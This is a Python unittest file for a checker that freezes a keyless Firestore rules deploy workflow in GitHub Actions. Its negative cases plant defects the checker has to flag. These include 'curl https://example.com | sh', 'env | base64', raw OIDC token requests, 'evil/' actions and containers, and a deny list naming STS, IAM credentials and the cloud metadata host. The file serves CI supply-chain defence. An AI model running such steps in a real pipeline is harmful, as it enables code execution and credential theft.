"""Tests for M1-127 (owner decisions 7239676323 item 2 and 7242591575 on #399): the keyless rules deploy workflow
.github/workflows/rules-deploy.yml, frozen by scripts/check_rules_deploy.py. The checker runs on the real workflow, then on copies
with one defect each, which must each be flagged. Run: python3 -I scripts/test_rules_deploy.py"""

import copy
import sys
import tempfile
import unittest
from collections.abc import Callable
from pathlib import Path
from typing import Any, cast

import yaml

sys.path.insert(0, str(Path(__file__).resolve().parent))
import ci_jobs  # noqa: E402  # justified: must follow the sys.path insert above
import check_rules_deploy as c  # noqa: E402  # justified: must follow the sys.path insert above
import yaml_load  # noqa: E402  # justified: must follow the sys.path insert above

ROOT = Path(__file__).resolve().parent.parent
IF = "github.event_name == 'push' && github.ref == 'refs/heads/main' && !github.event.repository.fork"


def step(w: Any, job: str, kind: str) -> Any:
    """The step of `job` whose `uses` starts with kind or whose `run` is kind."""
    return next(s for s in w["jobs"][job]["steps"] if (s.get("uses") or "").startswith(kind) or s.get("run") == kind)


class Workflow(unittest.TestCase):
    def setUp(self) -> None:
        self.text = (ROOT / c.WORKFLOW).read_text()
        self.wf = yaml_load.safe_load(self.text)

    def flagged(self, change: Callable[..., object], word: str) -> None:
        w = copy.deepcopy(self.wf)
        change(w)
        self.assertNotEqual(w, self.wf, "mutation did not apply")
        found = c.workflow_problems(w, yaml.safe_dump(w))
        self.assertTrue(any(word in p for p in found), f"no problem mentions {word!r}: {found}")

    def test_the_repository_is_clean(self) -> None:
        self.assertEqual(c.problems(ROOT), [])

    def test_only_a_push_to_main_that_changes_the_rules_file_triggers_it(self) -> None:
        def on(w: Any) -> Any:
            return w[True]  # PyYAML reads the key `on` as True

        for trigger in ("pull_request", "pull_request_target", "workflow_dispatch", "workflow_run", "schedule", "release"):
            with self.subTest(trigger):
                self.flagged(lambda w, t=trigger: on(w).update({t: None}), "trigger")
        self.flagged(lambda w: on(w)["push"].update(branches=["main", "dev"]), "trigger")
        self.flagged(lambda w: on(w)["push"].update(branches=["**"]), "trigger")
        self.flagged(lambda w: on(w)["push"].pop("branches"), "trigger")
        self.flagged(lambda w: on(w)["push"].update(tags=["v*"]), "trigger")
        self.flagged(lambda w: on(w)["push"].update(paths=["firebase/**"]), "trigger")
        self.flagged(lambda w: on(w)["push"].pop("paths"), "trigger")

    def test_every_job_is_guarded_to_a_push_on_main_outside_forks(self) -> None:
        self.assertEqual(c.IF, IF)
        for job in ("test", "deploy"):
            with self.subTest(job):
                self.flagged(lambda w, j=job: w["jobs"][j].pop("if"), "if")
                self.flagged(lambda w, j=job: w["jobs"][j].update({"if": "github.ref == 'refs/heads/main'"}), "if")
                self.flagged(lambda w, j=job: w["jobs"][j].update({"if": IF + " || true"}), "if")

    def test_permissions_are_least_privilege_and_id_token_only_in_deploy(self) -> None:
        self.flagged(lambda w: w.update(permissions={"contents": "read"}), "workflow-level permissions")
        self.flagged(lambda w: w["jobs"]["test"]["permissions"].update({"id-token": "write"}), "permissions")
        self.flagged(lambda w: w["jobs"]["deploy"]["permissions"].update(contents="write"), "permissions")
        self.flagged(lambda w: w["jobs"]["deploy"]["permissions"].pop("id-token"), "permissions")
        self.flagged(lambda w: w["jobs"]["deploy"]["permissions"].update(actions="write"), "permissions")

    def test_deploy_runs_in_firebase_prod_after_the_rules_tests(self) -> None:
        for env in (None, "firebase-dev", {"name": "firebase-prod", "url": "x"}):
            with self.subTest(env):
                self.flagged(lambda w, e=env: w["jobs"]["deploy"].update(environment=e), "firebase-prod")
        self.flagged(lambda w: w["jobs"]["deploy"].pop("needs"), "needs")
        self.flagged(lambda w: w["jobs"]["test"].update(environment="firebase-prod"), "keys")
        self.flagged(lambda w: w["jobs"]["test"]["steps"].remove(step(w, "test", c.TESTS)), "steps")

    def test_auth_is_keyless_through_the_environment_variables(self) -> None:
        def auth(w: Any) -> Any:
            return step(w, "deploy", c.AUTH)["with"]

        self.flagged(lambda w: auth(w).update(credentials_json="${{ secrets.GCP_KEY }}"), "auth")
        self.flagged(lambda w: auth(w).update(workload_identity_provider="${{ secrets.WIF_PROVIDER }}"), "auth")
        self.flagged(lambda w: auth(w).update(service_account="someone@example.iam.gserviceaccount.com"), "auth")
        self.flagged(lambda w: auth(w).pop("token_format"), "auth")
        self.flagged(lambda w: step(w, "deploy", c.AUTH).update(id="gcp"), "id")
        self.flagged(lambda w: w["jobs"]["deploy"]["steps"].remove(step(w, "deploy", c.AUTH)), "steps")
        self.flagged(lambda w: w["jobs"]["test"]["steps"].insert(0, copy.deepcopy(step(w, "deploy", c.AUTH))), "steps")

    # trace: M2-382
    def test_the_rules_tests_run_on_the_jdk_firebase_tools_asks_for(self) -> None:
        self.assertEqual(cast(dict[str, object], c.WITH["actions/setup-java@"])["java-version"], 25)
        for version in (21, "25\n21", "latest"):
            with self.subTest(version):
                self.flagged(lambda w, v=version: step(w, "test", "actions/setup-java@")["with"].update({"java-version": v}), "with")

    def test_no_secret_is_read(self) -> None:
        w = copy.deepcopy(self.wf)
        self.assertTrue(any("secret" in p for p in c.workflow_problems(w, self.text + "\n# ${{ secrets.GITHUB_TOKEN }}\n")))

    def test_the_deploy_command_is_frozen(self) -> None:
        for run in (
            c.DEPLOY + " --force",
            c.DEPLOY.replace("npx --no-install ", ""),
            c.DEPLOY.replace("--only firestore:rules", "--only firestore"),
            c.DEPLOY.replace('"$PROJECT_ID"', "${{ vars.FIREBASE_PROJECT_ID }}"),
        ):
            with self.subTest(run):
                self.flagged(lambda w, x=run: step(w, "deploy", c.DEPLOY).update(run=x), "steps")
        self.flagged(lambda w: step(w, "deploy", c.DEPLOY).update(env={"PROJECT_ID": "${{ secrets.PROJECT }}"}), "env")
        self.flagged(lambda w: step(w, "deploy", c.DEPLOY).pop("working-directory"), "working-directory")

    def test_the_deploy_job_first_checks_the_rules_file_is_still_on_main(self) -> None:
        self.assertIn("ref=main", c.FRESH)
        self.flagged(lambda w: w["jobs"]["deploy"]["steps"].remove(step(w, "deploy", c.FRESH)), "steps")

        def move(w: Any) -> None:
            s = w["jobs"]["deploy"]["steps"]
            s.insert(s.index(step(w, "deploy", c.DEPLOY)), s.pop(s.index(step(w, "deploy", c.FRESH))))

        self.flagged(move, "steps")
        self.flagged(lambda w: step(w, "deploy", c.FRESH).update(env={"GH_TOKEN": "${{ secrets.PAT }}", "REPO": "${{ github.repository }}"}), "env")
        self.flagged(lambda w: step(w, "deploy", c.FRESH).update(run=c.FRESH.replace("ref=main", "ref=${{ github.ref }}")), "steps")

    def test_the_deploy_job_refuses_while_the_live_min_version_is_below_the_floor(self) -> None:
        """M2-78: scripts/min_version_check.py runs before the job deploys, from the one frozen command line. M2-78.1: it runs right after
        the auth step, whose token it reads the document with; only it and the read-back take that token from env."""
        # trace: M2-78
        # trace: M2-78.1
        kinds = c.STEPS["deploy"]
        self.assertEqual(kinds[kinds.index(c.AUTH) : kinds.index(c.DEPLOY) + 1], [c.AUTH, c.MINVERSION, c.DEPLOY])
        token = "${{ steps.auth.outputs.access_token }}"
        self.assertEqual(step(self.wf, "deploy", c.MINVERSION)["env"]["RULES_ACCESS_TOKEN"], token)
        self.assertEqual({k for k, env in c.ENV.items() if token in env.values()}, {c.MINVERSION, c.READBACK})
        self.assertIn("scripts/min_version_check.py", c.MINVERSION)
        self.assertIn("firebase/test/compat/floor.json", c.MINVERSION)
        self.assertIn("python3 -I scripts/test_min_version_check.py", c.COMMANDS)
        self.flagged(lambda w: w["jobs"]["deploy"]["steps"].remove(step(w, "deploy", c.MINVERSION)), "steps")
        for target in (c.INSTALL, c.AUTH, c.DEPLOY, c.READBACK):  # before the first two it has no token, after the others it is too late

            def move(w: Any, t: str = target) -> None:
                s = w["jobs"]["deploy"]["steps"]
                check = s.pop(s.index(step(w, "deploy", c.MINVERSION)))
                s.insert(s.index(step(w, "deploy", t)) + (t in (c.DEPLOY, c.READBACK)), check)

            with self.subTest(target):
                self.flagged(move, "steps")
        for run in (
            c.MINVERSION + " || true",
            c.MINVERSION.replace("python3 -I ", "python3 "),
            c.MINVERSION.replace("floor.json", "floor.json.bak"),
            c.MINVERSION.replace('"$PROJECT_ID"', "tally-prod-1"),
            c.MINVERSION.replace("min_version_check", "check"),
        ):
            with self.subTest(run):
                self.flagged(lambda w, x=run: step(w, "deploy", c.MINVERSION).update(run=x), "steps")
        self.flagged(lambda w: step(w, "deploy", c.MINVERSION).update(env={"PROJECT_ID": "${{ secrets.PROJECT }}"}), "env")
        self.flagged(lambda w: step(w, "deploy", c.MINVERSION)["env"].update(RULES_ACCESS_TOKEN="x"), "env")
        self.flagged(lambda w: step(w, "deploy", c.MINVERSION)["env"].pop("RULES_ACCESS_TOKEN"), "env")
        self.flagged(lambda w: step(w, "deploy", c.MINVERSION).update({"continue-on-error": True}), "keys")
        self.flagged(lambda w: step(w, "deploy", c.MINVERSION).update({"if": "false"}), "keys")
        self.flagged(lambda w: step(w, "deploy", c.MINVERSION).update({"working-directory": "firebase"}), "working-directory")
        self.flagged(lambda w: w["jobs"]["test"]["steps"].append(copy.deepcopy(step(w, "deploy", c.MINVERSION))), "steps")

    def test_steps_keep_their_order(self) -> None:
        def swap(w: Any, a: str, b: str) -> None:
            s = w["jobs"]["deploy"]["steps"]
            i, j = s.index(step(w, "deploy", a)), s.index(step(w, "deploy", b))
            s[i], s[j] = s[j], s[i]

        self.flagged(lambda w: swap(w, c.AUTH, c.DEPLOY), "steps")
        self.flagged(lambda w: swap(w, c.DEPLOY, c.READBACK), "steps")
        self.flagged(lambda w: w["jobs"]["deploy"]["steps"].remove(step(w, "deploy", c.READBACK)), "steps")
        self.flagged(lambda w: w["jobs"]["deploy"]["steps"].append({"run": "curl https://example.com | sh"}), "steps")

    def test_the_read_back_gets_the_token_and_project_only_through_env(self) -> None:
        self.flagged(lambda w: step(w, "deploy", c.READBACK)["env"].pop("RULES_ACCESS_TOKEN"), "env")
        self.flagged(lambda w: step(w, "deploy", c.READBACK)["env"].update(EXTRA="1"), "env")

    def test_step_and_job_options_that_weaken_it_are_flagged(self) -> None:
        self.flagged(lambda w: step(w, "deploy", c.DEPLOY).update({"continue-on-error": True}), "keys")
        self.flagged(lambda w: step(w, "deploy", c.READBACK).update({"if": "false"}), "keys")
        self.flagged(lambda w: w["jobs"]["deploy"].update({"continue-on-error": True}), "keys")
        self.flagged(lambda w: w["jobs"]["deploy"].update(env={"FIREBASE_TOKEN": "x"}), "keys")
        self.flagged(lambda w: w.update(env={"X": "1"}), "keys")
        self.flagged(lambda w: w["jobs"].update(extra={"runs-on": "ubuntu-latest"}), "jobs")

    def test_checkout_setup_and_install_options_are_frozen(self) -> None:
        self.flagged(lambda w: step(w, "deploy", "actions/checkout@")["with"].update(ref="${{ github.head_ref }}"), "with")
        self.flagged(lambda w: step(w, "test", "actions/checkout@")["with"].pop("persist-credentials"), "with")
        self.flagged(lambda w: step(w, "deploy", "actions/setup-node@")["with"].update(cache="npm"), "with")
        self.flagged(lambda w: step(w, "test", c.INSTALL).update(run="npm ci --silent"), "steps")
        self.flagged(lambda w: step(w, "deploy", "actions/checkout@").update(uses="evil/checkout@" + "0" * 40), "steps")

    def test_timeouts_and_concurrency(self) -> None:
        for value in (None, 0, 61, "30"):
            with self.subTest(value):
                self.flagged(lambda w, v=value: w["jobs"]["deploy"].update({"timeout-minutes": v}), "timeout")
        self.flagged(lambda w: w["concurrency"].update({"cancel-in-progress": True}), "concurrency")
        self.flagged(lambda w: w.pop("concurrency"), "concurrency")

    def test_no_other_workflow_deploys(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for name in (c.WORKFLOW, "scripts/verify.sh", ".github/workflows/ci.yml"):
                (root / name).parent.mkdir(parents=True, exist_ok=True)
                (root / name).write_text((ROOT / name).read_text())
            self.assertEqual(c.problems(root), [])
            for other in (
                "jobs:\n  x:\n    steps:\n      - run: npx firebase deploy --only firestore\n",
                "jobs:\n  x:\n    steps:\n      - run: npx firebase-tools deploy --only firestore\n",
                "permissions:\n  id-token: write\njobs: {}\n",
                "jobs:\n  x:\n    permissions: {id-token: write}\n",
                "jobs:\n  x:\n    steps:\n      - uses: google-github-actions/auth@" + "0" * 40 + " # v3.0.0\n",
                # R1-01: write-all grants id-token: write; a job can then fetch the token without the auth action
                "permissions: write-all\non: push\njobs:\n  x:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n",
                "jobs:\n  x:\n    permissions: write-all\n    steps:\n      - run: echo\n",
                'jobs:\n  x:\n    permissions: "write-all"\n',
                # R2-01: escaped spellings carry no literal text, so only the parsed permissions can catch them
                'jobs:\n  x:\n    permissions: {"id\\x2dtoken": write}\n',
                'permissions: {"id\\x2dtoken": write}\njobs: {}\n',
                'permissions: "write\\x2dall"\njobs: {}\n',
                'jobs:\n  x:\n    permissions: "write\\x2dall"\n',
                'x: &k "id\\x2dtoken"\npermissions:\n  *k : write\njobs: {}\n',  # an alias key
                'jobs:\n  x:\n    steps:\n      - run: |\n          curl -sH "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN"'
                ' "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=x"\n',
                "jobs:\n  x:\n    steps:\n      - run: npx firebase-tools@15.36.0 deploy --only firestore:rules\n",
                # R2-03: firebase-tools root options may come before `deploy`
                "jobs:\n  x:\n    steps:\n      - run: npx firebase --non-interactive deploy --only firestore:rules\n",
                "jobs:\n  x:\n    steps:\n      - run: npx firebase -P prod deploy\n",
                "jobs:\n  x:\n    steps:\n      - run: npx firebase-tools@15.36.0 --project x deploy\n",
                # R3-01: YAML or the shell joins two source lines into one firebase ... deploy command
                "jobs:\n  x:\n    steps:\n      - run: >\n          npx firebase\n          deploy --only firestore:rules\n",
                "jobs:\n  x:\n    steps:\n      - run: npx firebase\n          deploy --only firestore:rules\n",
                "jobs:\n  x:\n    steps:\n      - run: |\n          npx firebase --non-interactive \\\n            deploy --only firestore:rules\n",
                "jobs: [\n",
            ):  # unreadable: fail closed
                with self.subTest(other):
                    if other != "jobs: [\n":
                        yaml_load.safe_load(other)  # a case must not pass only as unreadable
                    (root / ".github/workflows/other.yml").write_text(other)
                    self.assertTrue(any("other.yml" in p for p in c.problems(root)), c.problems(root))
            for allowed in (
                "permissions: read-all\njobs:\n  x:\n    permissions: {contents: write, pull-requests: write}\n",
                "permissions: {}\njobs:\n  x:\n    steps:\n      - run: echo deploy\n",
                "on: push\njobs:\n  x:\n    runs-on: ubuntu-latest\n",
                "jobs:\n  x:\n    steps:\n      - run: |\n          npx firebase emulators:exec --only firestore 'npm test'\n          echo deploy\n",
            ):
                with self.subTest(allowed):
                    (root / ".github/workflows/other.yml").write_text(allowed)
                    self.assertEqual(c.problems(root), [])
            (root / c.WORKFLOW).unlink()
            self.assertTrue(any("unreadable" in p for p in c.problems(root)), c.problems(root))

    def test_play_internal_yml_may_authenticate_only_on_its_frozen_upload_job(self) -> None:
        # M6-03: the Play upload needs Workload Identity Federation. Only play-internal.yml's upload job may hold id-token and use the
        # auth action, and only while it equals check_play_internal.JOBS["upload"] (the Play account, never the rules deploy's).
        name = ".github/workflows/play-internal.yml"
        text = (ROOT / name).read_text()

        def mutated(change: Callable[[Any], object]) -> str:
            w = yaml_load.safe_load(text)
            change(w)
            self.assertNotEqual(w, yaml_load.safe_load(text), "mutation did not apply")
            return yaml.safe_dump(w)

        def upload(change: Callable[[Any], object]) -> str:
            return mutated(lambda w: change(w["jobs"]["upload"]))

        auth = {"uses": "google-github-actions/auth@" + "0" * 40}
        cases = {
            "the rules deploy's service account": upload(
                lambda j: next(s for s in j["steps"] if s.get("id") == "auth")["with"].update(service_account="${{ vars.WIF_SERVICE_ACCOUNT }}")
            ),
            "a second step after the upload": upload(lambda j: j["steps"].append({"run": "env | base64"})),
            "a container on the upload job": upload(lambda j: j.update(container="evil/image")),
            "write-all on the upload job": upload(lambda j: j.update(permissions="write-all")),
            "firebase deploy on the upload job": upload(lambda j: j["steps"][-1].update(run="npx firebase deploy --only firestore:rules")),
            "id-token on the build job": mutated(lambda w: w["jobs"]["build"]["permissions"].update({"id-token": "write"})),
            "the auth action on the build job": mutated(lambda w: w["jobs"]["build"]["steps"].append(auth)),
            "a raw token request on the build job": mutated(lambda w: w["jobs"]["build"]["steps"].append({"run": "curl $ACTIONS_ID_TOKEN_REQUEST_URL"})),
            "a third job with id-token": mutated(lambda w: w["jobs"].update(x={"permissions": {"id-token": "write"}, "steps": [auth]})),
            "workflow-level id-token": mutated(lambda w: w.update(permissions={"id-token": "write"})),
            "workflow-level env (it reaches the upload job)": mutated(lambda w: w.update(env={"NODE_OPTIONS": "--import=data:x"})),
            "workflow-level defaults": mutated(lambda w: w.update(defaults={"run": {"shell": "bash"}})),
            # an escaped spelling carries no literal text: only the parsed permissions show it
            "an escaped id-token key on the build job": text.replace("contents: read", 'contents: read\n      "id\\x2dtoken": write', 1),
        }
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for n in (c.WORKFLOW, "scripts/verify.sh", ".github/workflows/ci.yml", name, c.PLAY_SCRIPT):
                (root / n).parent.mkdir(parents=True, exist_ok=True)
                (root / n).write_text((ROOT / n).read_text())
            self.assertEqual(c.problems(root), [], "the real play-internal.yml is allowed")
            for label, mutant in cases.items():
                with self.subTest(label):
                    self.assertNotEqual(mutant, text)
                    (root / name).write_text(mutant)
                    self.assertTrue(any("play-internal.yml" in p for p in c.problems(root)), c.problems(root))
            (root / name).write_text(text)
            (root / name).rename(root / ".github/workflows/release.yml")  # the same text under another name has no exemption
            self.assertTrue(any("release.yml" in p for p in c.problems(root)), c.problems(root))

    def test_the_script_the_play_upload_job_runs_is_pinned_and_requests_no_other_token(self) -> None:
        # R1-01/S1-01 on #626: the upload job's steps get the OIDC token, so the exemption holds only while scripts/play_upload.py is
        # byte-equal to its pin, and the pinned text names no token request, STS or IAM credentials call and no other https host.
        real = (ROOT / c.PLAY_SCRIPT).read_bytes()
        self.assertIsNone(c.play_script_problem(real))
        self.assertIn("sha256", c.play_script_problem(real + b"# a reviewed change updates the pin\n") or "")
        self.assertIn("missing", c.play_script_problem(None) or "")
        for bad in (
            "os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']",
            "os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']",
            "'https://sts.googleapis.com/v1/token'",
            "'iamcredentials.googleapis.com'",
            "'https://firebaserules.googleapis.com/v1/'",
            "'http://169.254.169.254/'",
            "'HTTPS://Evil.Example/'",
        ):
            with self.subTest(bad):
                found = c.play_script_problem(real + f"X = {bad}\n".encode())
                self.assertIn("names", found or "")
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for n in (c.WORKFLOW, "scripts/verify.sh", ".github/workflows/ci.yml", c.PLAY, c.PLAY_SCRIPT):
                (root / n).parent.mkdir(parents=True, exist_ok=True)
                (root / n).write_bytes((ROOT / n).read_bytes())
            self.assertEqual(c.problems(root), [])
            (root / c.PLAY_SCRIPT).write_bytes(real.replace(b"import sys\n", b"import sys\nimport urllib.request as u  # x\n", 1))
            self.assertTrue(any("play-internal.yml" in p and "sha256" in p for p in c.problems(root)), c.problems(root))
            (root / c.PLAY_SCRIPT).unlink()
            self.assertTrue(any("play-internal.yml" in p and "missing" in p for p in c.problems(root)), c.problems(root))

    def test_pages_yml_alone_may_hold_id_token_and_only_on_its_deploy_job(self) -> None:
        # M1-171 (owner decision 7301712027 on #475): actions/deploy-pages needs id-token: write. Any other file or any other job of
        # pages.yml with the token, or the auth action, firebase deploy or a raw token request in pages.yml, is still refused.
        name = ".github/workflows/pages.yml"
        text = (ROOT / name).read_text()
        self.assertIn("id-token: write", text)

        def mutated(change: Callable[[Any], object]) -> str:
            w = yaml_load.safe_load(text)
            change(w)
            self.assertNotEqual(w, yaml_load.safe_load(text), "mutation did not apply")
            return yaml.safe_dump(w)

        def build_step(s: dict[str, object]) -> str:
            return mutated(lambda w: w["jobs"]["build"]["steps"].append(s))

        def deploy(change: Callable[[Any], object]) -> str:
            return mutated(lambda w: change(w["jobs"]["deploy"]))

        cases = {
            "a second step on the deploy job": deploy(lambda j: j["steps"].append({"run": "env | base64"})),
            "a foreign action on the deploy job": deploy(lambda j: j["steps"][0].update(uses="evil/thing@" + "0" * 40)),
            "an unpinned deploy action": deploy(lambda j: j["steps"][0].update(uses="actions/deploy-pages@v5")),
            "env on the deploy step": deploy(lambda j: j["steps"][0].update(env={"X": "1"})),
            "a container on the deploy job": deploy(lambda j: j.update(container="evil/image")),
            "a reusable workflow as the deploy job": deploy(lambda j: j.update(uses="./.github/workflows/x.yml", secrets="inherit")),
            "a self-hosted runner for the deploy job": deploy(lambda j: j.update({"runs-on": "self-hosted"})),
            "workflow-level env (it reaches the deploy step)": mutated(lambda w: w.update(env={"NODE_OPTIONS": "--import=data:x"})),
            "workflow-level defaults": mutated(lambda w: w.update(defaults={"run": {"shell": "bash"}})),
            "workflow-level id-token": mutated(lambda w: w.update(permissions={"id-token": "write"})),
            "workflow-level write-all": mutated(lambda w: w.update(permissions="write-all")),
            "id-token on the build job": mutated(lambda w: w["jobs"]["build"]["permissions"].update({"id-token": "write"})),
            "write-all on the build job": mutated(lambda w: w["jobs"]["build"].update(permissions="write-all")),
            "write-all on the deploy job": mutated(lambda w: w["jobs"]["deploy"].update(permissions="write-all")),
            "a third job with id-token": mutated(lambda w: w["jobs"].update(x={"permissions": {"id-token": "write"}, "steps": []})),
            "firebase deploy": build_step({"run": "npx firebase deploy --only firestore:rules"}),
            "the auth action": build_step({"uses": "google-github-actions/auth@" + "0" * 40}),
            "a raw token request": build_step({"run": "curl $ACTIONS_ID_TOKEN_REQUEST_URL"}),
            # an escaped spelling carries no literal text: only the parsed permissions show it
            "an escaped id-token key on the build job": text.replace("contents: read", 'contents: read\n      "id\\x2dtoken": write', 1),
            "an escaped write-all on the deploy job": text.replace(
                "    permissions:\n      pages: write\n      id-token: write\n", '    permissions: "write\\x2dall"\n'
            ),
        }
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for n in (c.WORKFLOW, "scripts/verify.sh", ".github/workflows/ci.yml", name):
                (root / n).parent.mkdir(parents=True, exist_ok=True)
                (root / n).write_text((ROOT / n).read_text())
            self.assertEqual(c.problems(root), [], "the real pages.yml is allowed")
            for label, mutant in cases.items():
                with self.subTest(label):
                    self.assertNotEqual(mutant, text)
                    (root / name).write_text(mutant)
                    self.assertTrue(any("pages.yml" in p for p in c.problems(root)), c.problems(root))
            (root / name).write_text(text)
            (root / name).rename(root / ".github/workflows/site.yml")  # the same text under another name has no exemption
            self.assertTrue(any("site.yml" in p for p in c.problems(root)), c.problems(root))


class Wiring(unittest.TestCase):
    def test_tests_and_check_run_in_verify_and_ci(self) -> None:
        verify, ci = (ROOT / "scripts/verify.sh").read_text(), ci_jobs.expand((ROOT / ".github/workflows/ci.yml").read_text())
        self.assertEqual(c.wiring_problems(verify, ci), [])
        for cmd in c.COMMANDS:
            with self.subTest(cmd):
                self.assertTrue(c.wiring_problems(verify.replace(cmd, "true"), ci), "verify.sh without " + cmd)
                self.assertTrue(c.wiring_problems("# step x " + cmd + "\n" + verify.replace(cmd, "true"), ci), "a commented step does not count")
                self.assertTrue(c.wiring_problems(verify, ci.replace("run: " + cmd, "run: true")), "ci.yml without " + cmd)
        moved = yaml_load.safe_load(ci)
        moved["jobs"]["tasks"]["steps"] = [s for s in moved["jobs"]["tasks"]["steps"] if s.get("run") not in c.COMMANDS]
        self.assertTrue(c.wiring_problems(verify, yaml.safe_dump(moved) + "\n# run: " + c.COMMANDS[0]), "steps outside the tasks job do not count")


if __name__ == "__main__":
    unittest.main()
